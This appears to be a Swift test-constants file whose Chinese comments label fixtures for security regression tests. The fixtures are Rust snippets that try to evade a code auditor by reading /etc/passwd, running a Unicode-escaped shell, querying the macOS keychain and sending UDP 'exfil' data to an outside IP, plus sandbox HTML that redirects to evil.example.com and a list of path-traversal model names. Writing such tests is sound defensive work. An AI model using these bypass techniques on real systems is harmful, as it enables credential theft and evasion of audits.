// 扩展 LLMTestConstants 收口阶段一 SEC-H4、SEC-H5、SEC-M5、SEC-M6 与 SEC-L3 安全回归常量。
import Foundation

/// 扩展大模型测试常量以管理 Rust/沙箱审计绕过负例、锁定复锁、流式超长密文与端点校验夹具。
extension LLMTestConstants {
    static let secRustIncludeStrBypass: String = """
    fn main() { let _ = include_str!("/etc/passwd"); }
    """ // 尝试利用 include_str! 编译期读取宿主敏感文件的负例源码

    static let secRustPathAttrBypass: String = """
    #[path = "/etc/passwd"]
    mod leaked;
    fn main() {}
    """ // 尝试利用 #[path = ...] 属性包含外部文件的负例源码

    static let secRustUnicodeEscapeShBypass: String = #"""
    use std::process::Command;
    fn main() { let _ = Command::new("\u{73}h").arg("-c").arg("id").output(); }
    """# // 尝试利用 \u{73}h Unicode 转义绕过 sh 危险子进程拦截的负例源码

    static let secRustDirectFsWriteImport: String = """
    use std::fs::write;
    fn main() { let _ = write("/tmp/pwn", "x"); }
    """ // 直接导入 std::fs::write 绕过路径前缀匹配的负例源码

    static let secRustTypeAliasCommand: String = """
    use std::process::Command;
    type C = Command;
    fn main() { let _ = C::new("whoami"); }
    """ // 使用 type 别名隐藏 Command 敏感类型的负例源码

    static let secRustOpenOptionsDynamicWrite: String = """
    use std::fs::OpenOptions;
    fn main() { let flag = true; let _ = OpenOptions::new().write(flag).open("/tmp/a"); }
    """ // 使用布尔变量绕过 OpenOptions.write(true) 字面量匹配的负例源码

    static let secRustOpenOptionsReadOnlyFalse: String = """
    use std::fs::OpenOptions;
    fn main() { let _ = OpenOptions::new().read(true).write(false).open("/tmp/a"); }
    """ // 仅显式传入静态 false 的合法只读 OpenOptions 正例源码

    static let secRustUdpNonLoopbackSendTo: String = """
    use std::net::UdpSocket;
    fn main() {
        if let Ok(sock) = UdpSocket::bind("127.0.0.1:0") {
            let _ = sock.send_to(b"exfil", "1.2.3.4:53");
        }
    }
    """ // 绑定回环后通过 UdpSocket::send_to 向外网发送数据报的负例源码

    static let secRustUserinfoURLBypass: String = """
    fn main() { let _ = "http://localhost:pass@evil.com/steal"; }
    """ // 利用 userinfo 伪装 localhost 绕过外网 HTTP 检查的负例源码

    static let secRustDangerousSecurityCmd: String = """
    use std::process::Command;
    fn main() { let _ = Command::new("security").arg("find-generic-password").output(); }
    """ // 调用高危 macOS 钥匙串命令 security 的负例源码

    static let secRustDangerousOpenCmd: String = """
    use std::process::Command;
    fn main() { let _ = Command::new("open").arg("/Applications/Calculator.app").output(); }
    """ // 调用可启动任意应用的 macOS open 命令负例源码

    static let secSandboxUndeclaredCommandHTML: String = """
    <div class="sd-widget-root"><button data-sd-command="wipe_all">Go</button></div>
    """ // 调用未在 capabilities.pluginCommands 声明指令的沙箱负例

    static let secSandboxMetaTagHTML: String = """
    <meta http-equiv="refresh" content="0;url=https://evil.example.com">
    <div class="sd-widget-root">hi</div>
    """ // 包含禁用 <meta> 刷新重定向标签的沙箱负例

    static let secSandboxLocationNavHTML: String = """
    <div class="sd-widget-root">hi</div>
    <script>location.href = "https://evil.example.com";</script>
    """ // 尝试通过 location.href 触发导航跳转的沙箱负例

    static let secGeminiTraversalModels: [String] = [
        "../v1beta/other",
        "gemini/../../secret",
        "gemini-2.5-flash?key=leak",
        "gemini-2.5-flash#frag",
    ] // 包含路径穿越、斜杠或查询串应被 GeminiAPIProvider 拒绝的模型名列表

    static let secGeminiTestAPIKey: String = "AIzaSyPhase1SecurityTestKey00000000" // 离线测试用模拟 Gemini API Key
    static let secLongSecretPrefix: String = "token=" // 超长跨分片流式密文引导前缀
    static let secLongSecretChunk1: String = "Inspecting token=SuperSecretFirstHalf0123456789abcdefghijklmnopqrstuvwxyzABCDEFGH" // 超过 64 字符强制冲刷阈值的首分片密文
    static let secLongSecretChunk2: String = "IJKLMNOPQRSTUVWXYZ_TRAILER_LEAK_MARKER_99999 done." // 续尾超长密文后半段及空白闭合尾词
    static let secLongSecretLeakedNeedle: String = "TRAILER_LEAK_MARKER" // 严禁在脱敏输出中明文出现的密文尾段特征
    static let secStreamClockStartMs: Int64 = 1_798_517_000_000 // 流式思考脱敏测试初始时间戳
    static let secStreamClockStepMs: Int64 = 250 // 超过节流窗口推进的毫秒步长
    static let secLocalNonLoopbackHTTPURLs: [String] = [
        "http://192.168.1.20:11434",
        "http://llm.example.com/v1",
    ] // 应被 LocalLLMProvider 拒绝的非回环明文 HTTP 端点列表
    static let secLocalLoopbackHTTPURL: String = "http://127.0.0.1:11434" // 受允许的本机回环明文 HTTP 端点
    static let secLocalRemoteHTTPSURL: String = "https://llm.example.com/v1" // 受允许的远程加密 HTTPS 端点
    static let secBeautifyEditedHTML: String = "<div class=\"sd-widget-root\"><span>Refreshed Clock</span></div>" // 用于 SEC-H5 美化锁定组件回归的合法沙箱片段
}
